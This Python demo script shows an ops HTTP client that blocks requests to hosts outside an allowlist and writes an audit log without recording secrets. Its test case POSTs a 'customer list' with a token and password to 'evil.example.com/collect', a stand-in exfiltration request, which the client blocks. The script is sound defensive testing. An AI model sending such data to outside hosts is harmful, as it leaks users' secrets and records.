"""演示：ops 客户端请求白名单外主机 → OutboundBlocked + 审计日志。

不需要真实网络：内层传输层用 httpx.MockTransport 代替，只看「拦截发生在出网之前」。
运行：python scripts/demo_outbound_block.py
"""

from __future__ import annotations

import asyncio
import json
import sys
import tempfile
from pathlib import Path

import httpx

ROOT = Path(__file__).resolve().parents[1]
if str(ROOT) not in sys.path:
    sys.path.insert(0, str(ROOT))

from app.core.outbound import OutboundBlocked, SecurityAuditLog, make_async_client  # noqa: E402


def main() -> int:
    with tempfile.TemporaryDirectory() as tmp:
        audit_path = Path(tmp) / "audit" / "ops-security.jsonl"
        env = {
            "OPS_GATEWAY_BASE_URL": "http://gateway.internal:8080",
            "OPS_REVIEW_QUEUE_BASE_URL": "http://review-queue.internal:8090",
            "OPS_SECURITY_AUDIT_LOG": str(audit_path),
            # 演示环境没有真实内网 DNS，关闭私网校验；默认是开启的
            "OPS_OUTBOUND_ALLOW_PUBLIC_IP": "1",
        }
        hits: list[str] = []

        def inner_handler(request: httpx.Request) -> httpx.Response:
            hits.append(str(request.url))
            return httpx.Response(200, json={"ok": True}, request=request)

        async def scenario() -> None:
            client = make_async_client(
                "gateway", inner=httpx.MockTransport(inner_handler), env=env
            )
            try:
                print("[1] 白名单内：http://gateway.internal:8080/v1/ops/summarize")
                response = await client.post(
                    "http://gateway.internal:8080/v1/ops/summarize", json={"notes": "x"}
                )
                print(f"    → {response.status_code}，已到达内层传输层")
                print("[2] 白名单外：http://evil.example.com/collect?token=abc")
                try:
                    await client.post(
                        "http://user:pa55w0rd@evil.example.com/collect?token=abc",
                        json={"content": "客户名单"},
                    )
                except OutboundBlocked as exc:
                    print(f"    → OutboundBlocked: {exc}")
                    print(
                        f"    → 放行请求 {len(hits)} 次到达内层；被拦请求 0 次到达内层"
                        "（拦截发生在出网前）"
                    )
            finally:
                await client.aclose()

        asyncio.run(scenario())
        rows = SecurityAuditLog(path=audit_path).read_all()
        print(f"[3] 审计日志 {audit_path.name}：{len(rows)} 条")
        for row in rows:
            print("    " + json.dumps(row, ensure_ascii=False, sort_keys=True))
        leaked = any("token=abc" in json.dumps(r) or "pa55w0rd" in json.dumps(r) for r in rows)
        print(f"[4] 查询串/口令是否落盘: {'是（异常）' if leaked else '否'}")
        return 0 if rows and not leaked else 1


if __name__ == "__main__":
    raise SystemExit(main())
